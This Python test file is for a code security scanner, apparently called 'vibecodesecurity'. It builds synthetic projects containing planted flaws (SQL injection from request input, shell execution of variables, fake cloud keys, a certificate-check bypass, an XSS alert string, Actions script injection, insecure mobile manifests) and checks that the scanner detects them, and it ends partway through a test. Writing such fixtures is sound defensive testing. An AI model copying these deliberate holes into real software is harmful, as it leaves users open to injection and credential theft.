from __future__ import annotations

import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))

from vibecodesecurity.baseline import filter_findings, load_baseline, save_baseline
from vibecodesecurity.cli import run_scan
from vibecodesecurity.reporters import render_sarif


class TestVibecodingPromax(unittest.TestCase):
    def test_benchmark_recall_and_safe_decoys(self) -> None:
        """Verify true positives are caught and safe decoys do not trigger HIGH/CRITICAL false positives."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "routes").mkdir()
            (root / "app" / "Http").mkdir(parents=True)
            (root / "src").mkdir()
            (root / "composer.json").write_text('{"require":{"laravel/framework":"^12.0"}}', encoding="utf-8")

            # Vulnerable: route parity
            (root / "routes" / "web.php").write_text(
                """<?php
Route::middleware('auth')->group(function () {
    Route::post('/orders/{order}/parcel', [ShopController::class, 'parcel']);
    Route::post('/orders/{order}/cancel', [ShopController::class, 'cancel'])->middleware('right:cancel');
});
""",
                encoding="utf-8",
            )

            # Vulnerable: empty-secret HMAC + L1 SQLi + safe decoys
            (root / "app" / "Http" / "Vulnerable.php").write_text(
                """<?php
$ok = hash_equals(hash_hmac('sha256', $a, (string) config('services.x.secret')), $b);
$q = DB::raw("SELECT * FROM users WHERE name = '{$request->input('q')}'");
$workspace_id = 1;
// Safe decoys:
class Desk {
    public static function system(int $id): self { return new self(); }
}
$safe_hmac_secret = (string) config('services.y.secret');
$ok2 = $safe_hmac_secret !== '' && hash_equals(hash_hmac('sha256', $a, $safe_hmac_secret), $b);
$internal = 'count';
$safe_raw = DB::raw("sum({$internal})");
$ignored = shell_exec($cmd); // vibecodesecurity-ignore
""",
                encoding="utf-8",
            )

            # Vulnerable: JS template SQLi with L1 taint + secret + safe CORS
            (root / "src" / "api.ts").write_text(
                """const q = req.query.search;
db.query(`SELECT * FROM products WHERE name = '${q}'`);
const stripe = 'sk_live_' + '0123456789abcdefghij123456'; // not contiguous
const real_aws = 'AKIA1234567890ABCDEF';
""",
                encoding="utf-8",
            )

            # Vulnerable: env template insecure cookie flag
            (root / ".env.example").write_text("SESSION_SECURE_COOKIE=false\n", encoding="utf-8")

            res = run_scan(root, run_sca=False, write_context_draft=True)
            by_rule_sev = {(f.rule_id, f.severity) for f in res.findings}

            # True positives caught
            self.assertIn(("AUTHZ-PATH-PARITY", "MEDIUM"), by_rule_sev)
            self.assertIn(("BROKEN-ACCESS-CONTROL", "LOW"), by_rule_sev)
            self.assertIn(("SQL-INJECTION", "HIGH"), by_rule_sev)
            self.assertIn(("HARDCODED-SECRET", "CRITICAL"), by_rule_sev)
            self.assertIn(("AUTH-SESSION-LIFECYCLE", "LOW"), by_rule_sev)

            # Safe decoys NOT flagged as HIGH/CRITICAL
            cmd_findings = [f for f in res.findings if f.rule_id == "COMMAND-INJECTION"]
            self.assertEqual(cmd_findings, [], "Declaration `function system()` and `vibecodesecurity-ignore` must not alert")

            internal_sql = [f for f in res.findings if f.rule_id == "SQL-INJECTION" and "internal" in f.snippet]
            self.assertTrue(all(f.severity == "INFO" for f in internal_sql))

            # Stack & rule auto-skip
            self.assertTrue(res.has_multi_tenant)
            self.assertFalse(res.has_ai_mcp)
            self.assertIn("LLM-PROMPT-INJECTION", res.rules_skipped)
            self.assertTrue((root / ".vibecodesecurity" / "context.draft.md").exists())

            # SARIF v2.1.0 output valid
            sarif = json.loads(render_sarif(res))
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(len(sarif["runs"][0]["results"]), len(res.findings))

            # Baseline suppresses all current findings
            bl_file = root / "baseline.json"
            save_baseline(bl_file, res.findings)
            kept, suppressed = filter_findings(res.findings, load_baseline(bl_file))
            self.assertEqual(len(kept), 0)
            self.assertEqual(suppressed, len(res.findings))

    def test_git_diff_scope_and_unborn_head(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            subprocess.run(["git", "init", "-b", "main", str(root)], check=True, capture_output=True)
            (root / "clean.php").write_text("<?php echo 'ok';\n", encoding="utf-8")
            (root / "new_bad.php").write_text("<?php $k = 'AKIA1234567890ABCDEF';\n", encoding="utf-8")

            res = run_scan(root, run_sca=False, write_context_draft=False, scope="diff")
            self.assertEqual(res.git_commit, "unborn")
            self.assertEqual(res.files_scanned, 2)
            self.assertTrue(any(f.rule_id == "HARDCODED-SECRET" for f in res.findings))

    def test_inline_ignore_previous_line(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "app.php").write_text(
                "<?php\n// vibecodesecurity-ignore\n$x = shell_exec($cmd);\n",
                encoding="utf-8",
            )
            res = run_scan(root, run_sca=False, write_context_draft=False)
            self.assertEqual([f for f in res.findings if f.rule_id == "COMMAND-INJECTION"], [])

    def test_ai_mcp_and_tenant_cross_path_detectors(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "src").mkdir()
            (root / "app" / "Jobs").mkdir(parents=True)
            (root / "app" / "Models").mkdir(parents=True)
            (root / "app" / "Models" / "Order.php").write_text(
                "<?php\n$tenant_id = 1;\n$all = Order::withoutGlobalScope('tenant')->get();\n",
                encoding="utf-8",
            )
            (root / "app" / "Jobs" / "NightlyReport.php").write_text(
                "<?php\n$rows = DB::table('orders')->get();\n",
                encoding="utf-8",
            )
            (root / "src" / "mcp_server.ts").write_text(
                """import { McpServer } from '@modelcontextprotocol/sdk/server/mcp.js';
const server = new McpServer({ name: 'demo', version: '1.0.0' });
server.tool('approve_payment', {
    amount: z.number(),
    confirmed: z.boolean(),
}, async (args) => {
    const messages = [{ role: 'system', content: `Review note: ${args.note}` }];
    return messages;
});
""",
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rule_ids = {f.rule_id for f in res.findings}
            self.assertTrue(res.has_ai_mcp)
            self.assertTrue(res.has_multi_tenant)
            self.assertIn("EXCESSIVE-AGENCY", rule_ids)
            self.assertIn("LLM-PROMPT-INJECTION", rule_ids)
            self.assertIn("TENANT-ISOLATION", rule_ids)
            # Ensure both withoutGlobalScope (HIGH) and NightlyReport (MEDIUM) were caught
            tenant_sevs = {f.severity for f in res.findings if f.rule_id == "TENANT-ISOLATION"}
            self.assertIn("HIGH", tenant_sevs)
            self.assertIn("MEDIUM", tenant_sevs)

    def test_code_quality_and_bug_detection(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "src").mkdir()
            (root / "src" / "buggy.py").write_text(
                "try:\n    do_work()\nexcept Exception:\n    pass\n"
                "def f():\n    try:\n        x()\n    except:\n        return None\n"
                "breakpoint()\n",
                encoding="utf-8",
            )
            (root / "src" / "buggy.ts").write_text(
                "try { save(); } catch (e) {}\ndebugger;\nconst api = 'http://localhost:3000/api';\n",
                encoding="utf-8",
            )
            res = run_scan(root, run_sca=False, write_context_draft=False)
            rule_ids = {f.rule_id for f in res.findings}
            self.assertIn("BUG-EMPTY-CATCH", rule_ids)
            self.assertIn("BUG-BARE-EXCEPT", rule_ids)
            self.assertIn("BUG-DEBUG-ARTIFACT", rule_ids)
            self.assertIn("BUG-LOCALHOST-HARDCODED", rule_ids)

    def test_mobile_source_and_apk_ipa_archive_scanning(self) -> None:
        import zipfile

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. Synthetic Android .apk
            apk = root / "app-release.apk"
            with zipfile.ZipFile(apk, "w") as zf:
                zf.writestr("AndroidManifest.xml", '<application android:debuggable="true" android:usesCleartextTraffic="true" />')
                zf.writestr("assets/.env", "API_KEY=AKIA1234567890ABCDEF\n")
                zf.writestr("assets/release.keystore", "fake-keystore-bytes")

            apk_res = run_scan(apk, run_sca=False, write_context_draft=False)
            apk_rules = {f.rule_id for f in apk_res.findings}
            self.assertEqual(apk_res.verdict, "FAIL")
            self.assertIn("MOBILE-DEBUGGABLE", apk_rules)
            self.assertIn("MOBILE-CLEARTEXT-TRAFFIC", apk_rules)
            self.assertIn("MOBILE-SENSITIVE-FILE-BUNDLED", apk_rules)
            self.assertIn("HARDCODED-SECRET", apk_rules)

            # 2. Synthetic iOS .ipa
            ipa = root / "MyApp.ipa"
            with zipfile.ZipFile(ipa, "w") as zf:
                zf.writestr(
                    "Payload/MyApp.app/Info.plist",
                    "<dict><key>NSAllowsArbitraryLoads</key><true/></dict>",
                )
                zf.writestr("Payload/MyApp.app/cert.p12", "fake-p12")

            ipa_res = run_scan(ipa, run_sca=False, write_context_draft=False)
            ipa_rules = {f.rule_id for f in ipa_res.findings}
            self.assertEqual(ipa_res.verdict, "FAIL")
            self.assertIn("MOBILE-IOS-ATS-DISABLED", ipa_rules)
            self.assertIn("MOBILE-SENSITIVE-FILE-BUNDLED", ipa_rules)

            # 3. Mobile source files (Flutter SharedPreferences + Android XML)
            src = root / "mobile_src"
            src.mkdir()
            (src / "auth.dart").write_text(
                "final prefs = SharedPreferences.getInstance(); prefs.setString('access_token', tok);\n",
                encoding="utf-8",
            )
            src_res = run_scan(src, run_sca=False, write_context_draft=False)
            self.assertIn("MOBILE-INSECURE-STORAGE", {f.rule_id for f in src_res.findings})

    def test_v13_fingerprint_stability_and_secret_redaction(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target_file = root / "config.php"
            raw_secret = "AKIA9999888877776666"
            target_file.write_text(f"<?php\n$k = '{raw_secret}';\n", encoding="utf-8")
            res1 = run_scan(root, run_sca=False, write_context_draft=False)
            sec1 = [f for f in res1.findings if f.rule_id == "HARDCODED-SECRET"][0]
            self.assertNotIn(raw_secret, sec1.snippet)
            self.assertIn("[REDACTED]", sec1.snippet)

            # Shift line numbers by adding comments above
            target_file.write_text(f"<?php\n// line 1\n// line 2\n$k = '{raw_secret}';\n", encoding="utf-8")
            res2 = run_scan(root, run_sca=False, write_context_draft=False)
            sec2 = [f for f in res2.findings if f.rule_id == "HARDCODED-SECRET"][0]
            self.assertEqual(sec1.fingerprint, sec2.fingerprint, "Fingerprint must survive line shifts")

    def test_v13_python_ast_iac_server_actions_and_config(self) -> None:
        from vibecodesecurity.reporters import render_compact

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "app" / "actions").mkdir(parents=True)
            (root / ".github" / "workflows").mkdir(parents=True)
            (root / "routes").mkdir()

            # Multi-line Python AST detection
            (root / "worker.py").write_text(
                "import subprocess, yaml\n"
                "subprocess.run(\n    ['ls'],\n    shell=True,\n)\n"
                "data = yaml.load(\n    raw,\n)\n"
                "cursor.execute(\n    f'SELECT * FROM users WHERE id = {uid}'\n)\n",
                encoding="utf-8",
            )
            # Next.js Server Action missing auth
            (root / "app" / "actions" / "orders.ts").write_text(
                "'use server';\nexport async function deleteOrder(id: string) { return id; }\n",
                encoding="utf-8",
            )
            # Multi-line Laravel route with middleware on next line (safe decoy)
            (root / "routes" / "web.php").write_text(
                "<?php\nRoute::middleware('auth')->group(function () {\n"
                "    Route::post('/orders/{id}/restore', [OrderController::class, 'restore'])\n"
                "        ->middleware('right:orders');\n});\n",
                encoding="utf-8",
            )
            # Dockerfile & GitHub Actions IaC
            (root / "Dockerfile").write_text("FROM python:latest\nENV API_SECRET=supersecretvalue123\n", encoding="utf-8")
            (root / ".github" / "workflows" / "ci.yml").write_text(
                "on: pull_request_target\njobs:\n  t:\n    steps:\n      - run: echo ${{ github.event.issue.title }}\n",
                encoding="utf-8",
            )
            # Mobile previous-line ignore works
            (root / "AndroidManifest.xml").write_text(
                "<!-- vibecodesecurity-ignore -->\n<application android:debuggable=\"true\" />\n",
                encoding="utf-8",
            )
            # Project config disables CODE-TODO-MARKER and ignores ignored_dir/
            (root / ".vibecodesecurity.json").write_text(
                json.dumps({"disabled_rules": ["IAC-DOCKER-LATEST-TAG"], "ignore_paths": ["ignored_dir"]}),
                encoding="utf-8",
            )
            (root / "ignored_dir").mkdir()
            (root / "ignored_dir" / "bad.php").write_text("<?php $k = 'AKIA1234567890ABCDEF';\n", encoding="utf-8")

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            self.assertIn("COMMAND-INJECTION", rules)
            self.assertIn("INSECURE-DESERIALIZATION", rules)
            self.assertIn("SQL-INJECTION", rules)
            self.assertIn("BROKEN-ACCESS-CONTROL", rules)
            self.assertIn("IAC-DOCKER-ROOT-USER", rules)
            self.assertIn("CI-GHA-PR-TARGET", rules)
            self.assertIn("CI-GHA-SCRIPT-INJECTION", rules)
            # Disabled rule and ignored path must not appear
            self.assertNotIn("IAC-DOCKER-LATEST-TAG", rules)
            self.assertFalse(any("ignored_dir/" in f.file for f in res.findings))
            # Multi-line Laravel route with right: on next line must not alert
            self.assertNotIn("AUTHZ-PATH-PARITY", rules)
            # Mobile prev-line ignore must suppress
            self.assertNotIn("MOBILE-DEBUGGABLE", rules)
            # Compact format output works
            from vibecodesecurity import __version__
            compact = render_compact(res)
            self.assertIn(f"vibecodesecurity {__version__}", compact)

    def test_v13_baseline_expiry(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "a.php").write_text("<?php $k = 'AKIA1234567890ABCDEF';\n", encoding="utf-8")
            res = run_scan(root, run_sca=False, write_context_draft=False)
            bl = root / "baseline.json"
            save_baseline(bl, res.findings, expire_days=30)
            data = json.loads(bl.read_text(encoding="utf-8"))
            self.assertIsNotNone(data["suppressed"][0]["expires"])
            kept, suppressed = filter_findings(res.findings, load_baseline(bl))
            self.assertEqual(len(kept), 0)
            self.assertEqual(suppressed, len(res.findings))

    def test_binary_axml_and_binary_plist_archive_scanning(self) -> None:
        import plistlib
        import struct
        import zipfile

        from vibecodesecurity.axml import decode_axml

        def _build_axml(utf8: bool) -> bytes:
            strings = [
                "http://schemas.android.com/apk/res/android",
                "application",
                "debuggable",
                "usesCleartextTraffic",
                "allowBackup",
            ]
            # Encode string pool
            encoded_strs = bytearray()
            offsets: list[int] = []
            for s in strings:
                offsets.append(len(encoded_strs))
                if utf8:
                    raw = s.encode("utf-8")
                    encoded_strs.extend(bytes([len(s), len(raw)]) + raw + b"\x00")
                else:
                    raw = s.encode("utf-16le")
                    encoded_strs.extend(struct.pack("<H", len(s)) + raw + b"\x00\x00")
            while len(encoded_strs) % 4 != 0:
                encoded_strs.append(0)
            strings_start = 28 + len(strings) * 4
            sp_size = strings_start + len(encoded_strs)
            flags = (1 << 8) if utf8 else 0
            sp_chunk = (
                struct.pack("<HHI", 0x0001, 28, sp_size)
                + struct.pack("<IIIII", len(strings), 0, flags, strings_start, 0)
                + b"".join(struct.pack("<I", o) for o in offsets)
                + bytes(encoded_strs)
            )
            # Start element <application android:debuggable="true" ...>
            attrs = b"".join(
                struct.pack("<IIIHBBI", 0, idx, 0xFFFFFFFF, 8, 0, 0x12, 0xFFFFFFFF)
                for idx in (2, 3, 4)
            )
            start_chunk = (
                struct.pack("<HHI", 0x0102, 16, 36 + len(attrs))
                + struct.pack("<II", 1, 0xFFFFFFFF)
                + struct.pack("<IIHHH", 0xFFFFFFFF, 1, 20, 20, 3)
                + struct.pack("<HHH", 0, 0, 0)
                + attrs
            )
            end_chunk = (
                struct.pack("<HHI", 0x0103, 16, 24)
                + struct.pack("<II", 1, 0xFFFFFFFF)
                + struct.pack("<II", 0xFFFFFFFF, 1)
            )
            body = sp_chunk + start_chunk + end_chunk
            return struct.pack("<HHI", 0x0003, 8, 8 + len(body)) + body

        # Malformed buffer does not crash
        self.assertIsNone(decode_axml(b"\x03\x00\x08\x00\xff\x00\x00\x00"))

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. UTF-8 and UTF-16LE binary AXML inside APK
            for label, utf8 in (("utf8", True), ("utf16", False)):
                apk = root / f"app-{label}.apk"
                with zipfile.ZipFile(apk, "w") as zf:
                    zf.writestr("AndroidManifest.xml", _build_axml(utf8=utf8))
                res = run_scan(apk, run_sca=False, write_context_draft=False)
                rules = {f.rule_id for f in res.findings}
                self.assertIn("MOBILE-DEBUGGABLE", rules, f"Failed for {label} AXML")
                self.assertIn("MOBILE-CLEARTEXT-TRAFFIC", rules, f"Failed for {label} AXML")
                self.assertIn("MOBILE-ALLOW-BACKUP", rules, f"Failed for {label} AXML")

            # 2. Binary bplist00 Info.plist inside IPA
            ipa = root / "MyApp.ipa"
            bplist = plistlib.dumps(
                {"NSAppTransportSecurity": {"NSAllowsArbitraryLoads": True}},
                fmt=plistlib.FMT_BINARY,
            )
            self.assertTrue(bplist.startswith(b"bplist"))
            with zipfile.ZipFile(ipa, "w") as zf:
                zf.writestr("Payload/MyApp.app/Info.plist", bplist)
            ipa_res = run_scan(ipa, run_sca=False, write_context_draft=False)
            self.assertIn("MOBILE-IOS-ATS-DISABLED", {f.rule_id for f in ipa_res.findings})

    def test_mobile_hardening_anti_crack_and_asset_protection(self) -> None:
        import plistlib
        import zipfile

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. APK with unhardened assets, unsigned META-INF, exported component, testOnly
            apk = root / "crackable.apk"
            with zipfile.ZipFile(apk, "w") as zf:
                zf.writestr(
                    "AndroidManifest.xml",
                    '<manifest><application android:testOnly="true">'
                    '<service android:name=".SyncService" android:exported="true" />'
                    '</application></manifest>',
                )
                zf.writestr("assets/index.android.bundle", "console.log('app');")
                zf.writestr("assets/index.android.bundle.map", '{"version":3}')
                zf.writestr("assets/users.sqlite", "SQLite format 3")
                zf.writestr("assets/license_config.json", '{"tier":"free"}')

            apk_res = run_scan(apk, run_sca=False, write_context_draft=False)
            apk_rules = {f.rule_id for f in apk_res.findings}
            self.assertIn("MOBILE-TEST-ONLY", apk_rules)
            self.assertIn("MOBILE-EXPORTED-COMPONENT", apk_rules)
            self.assertIn("MOBILE-UNOBFUSCATED-BUNDLE", apk_rules)
            self.assertIn("MOBILE-SOURCE-MAP-EXPOSED", apk_rules)
            self.assertIn("MOBILE-EMBEDDED-DATABASE", apk_rules)
            self.assertIn("MOBILE-SENSITIVE-ASSET-EXPOSED", apk_rules)
            self.assertIn("MOBILE-UNSIGNED-APK", apk_rules)
            self.assertIn("MOBILE-MISSING-SSL-PINNING", apk_rules)
            self.assertIn("MOBILE-MISSING-INTEGRITY-CHECK", apk_rules)

            # 2. Signed APK with pinning & integrity signals does NOT trigger missing advisories
            hardened_apk = root / "hardened.apk"
            with zipfile.ZipFile(hardened_apk, "w") as zf:
                zf.writestr("META-INF/CERT.RSA", b"fake-sig")
                zf.writestr("AndroidManifest.xml", '<application android:usesCleartextTraffic="false" android:allowBackup="false" />')
                zf.writestr("res/xml/network_security_config.xml", "<pin-set></pin-set>")
                zf.writestr("assets/config.json", '{"check":"PlayIntegrity"}')
            h_rules = {f.rule_id for f in run_scan(hardened_apk, run_sca=False, write_context_draft=False).findings}
            self.assertNotIn("MOBILE-UNSIGNED-APK", h_rules)
            self.assertNotIn("MOBILE-MISSING-SSL-PINNING", h_rules)
            self.assertNotIn("MOBILE-MISSING-INTEGRITY-CHECK", h_rules)

            # 3. IPA binary plist with UIFileSharingEnabled=true
            ipa = root / "shared.ipa"
            bplist = plistlib.dumps({"UIFileSharingEnabled": True}, fmt=plistlib.FMT_BINARY)
            with zipfile.ZipFile(ipa, "w") as zf:
                zf.writestr("Payload/MyApp.app/Info.plist", bplist)
            ipa_rules = {f.rule_id for f in run_scan(ipa, run_sca=False, write_context_draft=False).findings}
            self.assertIn("MOBILE-IOS-FILE-SHARING", ipa_rules)

            # 4. Mobile source: Gradle obfuscation disabled, TLS bypass, client bypass flag
            src = root / "mobile_app"
            src.mkdir()
            (src / "build.gradle.kts").write_text("buildTypes { release { isMinifyEnabled = false } }\n", encoding="utf-8")
            (src / "net.dart").write_text(
                "client.badCertificateCallback = (cert, host, port) => true;\n"
                "final bool isPremium = true;\n",
                encoding="utf-8",
            )
            src_rules = {f.rule_id for f in run_scan(src, run_sca=False, write_context_draft=False).findings}
            self.assertIn("MOBILE-OBFUSCATION-DISABLED", src_rules)
            self.assertIn("MOBILE-TLS-PINNING-BYPASS", src_rules)
            self.assertIn("MOBILE-CLIENT-BYPASS-FLAG", src_rules)

    def test_html_report_escaping_and_init_command(self) -> None:
        from vibecodesecurity.cli import init_project
        from vibecodesecurity.reporters import render_html

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. init --yes creates .vibecodesecurity.json
            rc = init_project(root, yes=True)
            self.assertEqual(rc, 0)
            cfg_file = root / ".vibecodesecurity.json"
            self.assertTrue(cfg_file.is_file())
            cfg = json.loads(cfg_file.read_text(encoding="utf-8"))
            self.assertEqual(cfg["fail_on"], "high")

            # 2. HTML report escapes raw <script> tags (no XSS inside report)
            (root / "xss.js").write_text("el.outerHTML = '<script>alert(1)</script>';\n", encoding="utf-8")
            res = run_scan(root, run_sca=False, write_context_draft=False)
            html_out = render_html(res, lang="vi")
            self.assertIn("<!doctype html>", html_out)
            self.assertNotIn("<script>alert(1)</script>", html_out)
            self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", html_out)

    def test_server_and_frontend_hardening(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "app" / "api" / "webhooks").mkdir(parents=True)
            (root / "app" / "api" / "auth").mkdir(parents=True)
            (root / "src" / "components").mkdir(parents=True)

            # Vulnerable backend
            (root / "order.php").write_text(
                "<?php\n"
                "$order->update($request->all());\n"
                "$wallet->decrement('balance', $amt);\n",
                encoding="utf-8",
            )
            (root / "app" / "api" / "webhooks" / "stripe.ts").write_text(
                "export async function POST(req: Request) { return Response.json({ ok: true }); }\n",
                encoding="utf-8",
            )
            (root / "app" / "api" / "auth" / "otp.ts").write_text(
                "export async function POST(req: Request) { return Response.json({ ok: true }); }\n",
                encoding="utf-8",
            )
            (root / "graphql.ts").write_text("const server = { introspection: true };\n", encoding="utf-8")

            # Vulnerable frontend
            (root / "src" / "components" / "App.tsx").write_text(
                "const key = process.env.NEXT_PUBLIC_STRIPE_SECRET;\n"
                "localStorage.setItem('access_token', tok);\n"
                "el.innerHTML = userHtml;\n"
                "export const A = () => <a href='https://x.com' target='_blank'>Go</a>;\n",
                encoding="utf-8",
            )
            (root / "index.html").write_text('<script src="http://cdn.example.com/a.js"></script>\n', encoding="utf-8")
            (root / "next.config.mjs").write_text("export default {};\n", encoding="utf-8")

            # Safe decoys (should NOT trigger)
            (root / "safe_order.php").write_text(
                "<?php\nDB::transaction(function () use ($w, $amt) {\n"
                "    $w->lockForUpdate()->decrement('balance', $amt);\n});\n",
                encoding="utf-8",
            )
            (root / "app" / "api" / "webhooks" / "verified.ts").write_text(
                "import crypto from 'crypto';\n"
                "export async function POST(req: Request) { return crypto.timingSafeEqual(a, b); }\n",
                encoding="utf-8",
            )
            (root / "src" / "components" / "Safe.tsx").write_text(
                "import DOMPurify from 'dompurify';\n"
                "el.innerHTML = DOMPurify.sanitize(userHtml);\n"
                "export const B = () => <a href='https://x.com' target='_blank' rel='noopener noreferrer'>Ok</a>;\n",
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            self.assertIn("SERVER-CLIENT-TRUSTED-PRICE", rules)
            self.assertIn("SERVER-RACE-CONDITION-BALANCE", rules)
            self.assertIn("SERVER-WEBHOOK-NO-SIGNATURE", rules)
            self.assertIn("SERVER-MISSING-RATE-LIMIT", rules)
            self.assertIn("SERVER-GRAPHQL-INTROSPECTION", rules)
            self.assertIn("FRONTEND-SECRET-ENV-PREFIX", rules)
            self.assertIn("FRONTEND-TOKEN-IN-LOCALSTORAGE", rules)
            self.assertIn("FRONTEND-INLINE-HTML-UNSANITIZED", rules)
            self.assertIn("FRONTEND-MIXED-CONTENT", rules)
            self.assertIn("FRONTEND-REVERSE-TABNABBING", rules)
            self.assertIn("FRONTEND-MISSING-CSP-HEADER", rules)

            # Safe decoys stayed quiet
            self.assertFalse(any(f.file == "safe_order.php" and f.rule_id == "SERVER-RACE-CONDITION-BALANCE" for f in res.findings))
            self.assertFalse(any(f.file.endswith("verified.ts") and f.rule_id == "SERVER-WEBHOOK-NO-SIGNATURE" for f in res.findings))
            self.assertFalse(any(f.file.endswith("Safe.tsx") for f in res.findings))

    def test_re_informed_mobile_rules_and_private_rules(self) -> None:
        import zipfile

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # 1. APK with RE-tool findings (user CA, strings.xml secret, debug symbols)
            apk = root / "re_target.apk"
            with zipfile.ZipFile(apk, "w") as zf:
                zf.writestr(
                    "res/xml/network_security_config.xml",
                    '<network-security-config><base-config><trust-anchors><certificates src="user" /></trust-anchors></base-config></network-security-config>',
                )
                zf.writestr(
                    "res/values/strings.xml",
                    '<resources><string name="payment_api_key">supersecretapikey12345</string></resources>',
                )
                zf.writestr("lib/arm64-v8a/app.sym", "debug symbols")
            apk_rules = {f.rule_id for f in run_scan(apk, run_sca=False, write_context_draft=False).findings}
            self.assertIn("MOBILE-NETWORK-USER-CA", apk_rules)
            self.assertIn("MOBILE-ANDROID-STRINGS-SECRET", apk_rules)
            self.assertIn("MOBILE-NATIVE-DEBUG-SYMBOLS", apk_rules)

            # 2. Safe decoy: user CA scoped strictly inside <debug-overrides>
            safe_apk = root / "safe_debug_ca.apk"
            with zipfile.ZipFile(safe_apk, "w") as zf:
                zf.writestr(
                    "res/xml/network_security_config.xml",
                    '<network-security-config><debug-overrides><trust-anchors><certificates src="user" /></trust-anchors></debug-overrides></network-security-config>',
                )
            safe_rules = {f.rule_id for f in run_scan(safe_apk, run_sca=False, write_context_draft=False).findings}
            self.assertNotIn("MOBILE-NETWORK-USER-CA", safe_rules)

            # 3. Private local rules (.vibecodesecurity/private-rules.json)
            proj = root / "proj"
            (proj / ".vibecodesecurity").mkdir(parents=True)
            (proj / ".vibecodesecurity" / "private-rules.json").write_text(
                json.dumps(
                    {
                        "rules": [
                            {
                                "id": "PRIVATE-INTERNAL-LICENSE-BYPASS",
                                "severity": "CRITICAL",
                                "pattern": r"ALLOW_INTERNAL_DEV_LICENSE",
                                "title": "Private internal bypass token found",
                                "extensions": [".ts"],
                            }
                        ]
                    }
                ),
                encoding="utf-8",
            )
            (proj / "app.ts").write_text("if (ALLOW_INTERNAL_DEV_LICENSE) unlock();\n", encoding="utf-8")
            (proj / "web.java").write_text("webView.setWebContentsDebuggingEnabled(true);\n", encoding="utf-8")
            proj_rules = {f.rule_id for f in run_scan(proj, run_sca=False, write_context_draft=False).findings}
            self.assertIn("PRIVATE-INTERNAL-LICENSE-BYPASS", proj_rules)
            self.assertIn("MOBILE-WEBVIEW-DEBUGGING", proj_rules)

    def test_multi_framework_and_mcp_server(self) -> None:
        from vibecodesecurity.mcp_server import _handle_request

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "server" / "api").mkdir(parents=True)
            (root / "app" / "controllers").mkdir(parents=True)

            # Spring Boot Java
            (root / "OrderController.java").write_text(
                'class OrderController {\n  @PostMapping("/orders")\n  public void create() { Runtime.getRuntime().exec(cmd); }\n}\n',
                encoding="utf-8",
            )
            # Ruby on Rails
            (root / "app" / "controllers" / "orders_controller.rb").write_text(
                "class OrdersController < ApplicationController\n"
                "  def create\n    Order.create(params.permit!)\n  end\nend\n",
                encoding="utf-8",
            )
            # Go Gin
            (root / "main.go").write_text(
                'package main\nfunc setup() { r.POST("/orders", createOrder) }\n',
                encoding="utf-8",
            )
            # Django DRF
            (root / "views.py").write_text(
                "@api_view(['POST'])\ndef create_order(request):\n    return None\n",
                encoding="utf-8",
            )
            # Nuxt server API
            (root / "server" / "api" / "orders.post.ts").write_text(
                "export default defineEventHandler(async (event) => ({ ok: true }));\n",
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            sources = {f.source for f in res.findings}
            self.assertIn("COMMAND-INJECTION", rules)
            self.assertIn("MASS-ASSIGNMENT", rules)
            self.assertIn("AUTHZ-PATH-PARITY", rules)
            self.assertIn("BROKEN-ACCESS-CONTROL", rules)
            self.assertTrue({"route-spring", "route-rails", "route-go", "route-django", "route-nuxt"}.issubset(sources))

            # MCP stdio JSON-RPC handlers
            init_resp = _handle_request({"jsonrpc": "2.0", "id": 1, "method": "initialize"})
            assert init_resp is not None
            self.assertEqual(init_resp["result"]["serverInfo"]["name"], "vibecodesecurity")
            list_resp = _handle_request({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
            assert list_resp is not None
            tool_names = {t["name"] for t in list_resp["result"]["tools"]}
            self.assertEqual(tool_names, {"scan_repo", "get_routes"})
            call_resp = _handle_request(
                {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "scan_repo", "arguments": {"path": str(root)}}}
            )
            assert call_resp is not None
            payload = json.loads(call_resp["result"]["content"][0]["text"])
            self.assertGreater(len(payload["findings"]), 0)

    def test_v14_web_configs_browser_sinks_and_check_url(self) -> None:
        import http.server
        import socketserver
        import threading

        from vibecodesecurity.url_check import check_live_url

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "nginx.conf").write_text("server { autoindex on; }\n", encoding="utf-8")
            (root / ".htaccess").write_text("Options +Indexes\n", encoding="utf-8")
            (root / "vercel.json").write_text('{"rewrites":[]}\n', encoding="utf-8")
            (root / "app.js").write_text(
                "window.addEventListener('message', (e) => doAction(e.data));\n"
                "const ws = new WebSocket('ws://api.example.com/ws');\n",
                encoding="utf-8",
            )
            (root / "settings.py").write_text("SESSION_COOKIE_SECURE = False\n", encoding="utf-8")
            # Safe decoy: postMessage with origin check
            (root / "safe_msg.js").write_text(
                "window.addEventListener('message', (e) => { if (e.origin !== 'https://ok.com') return; });\n",
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
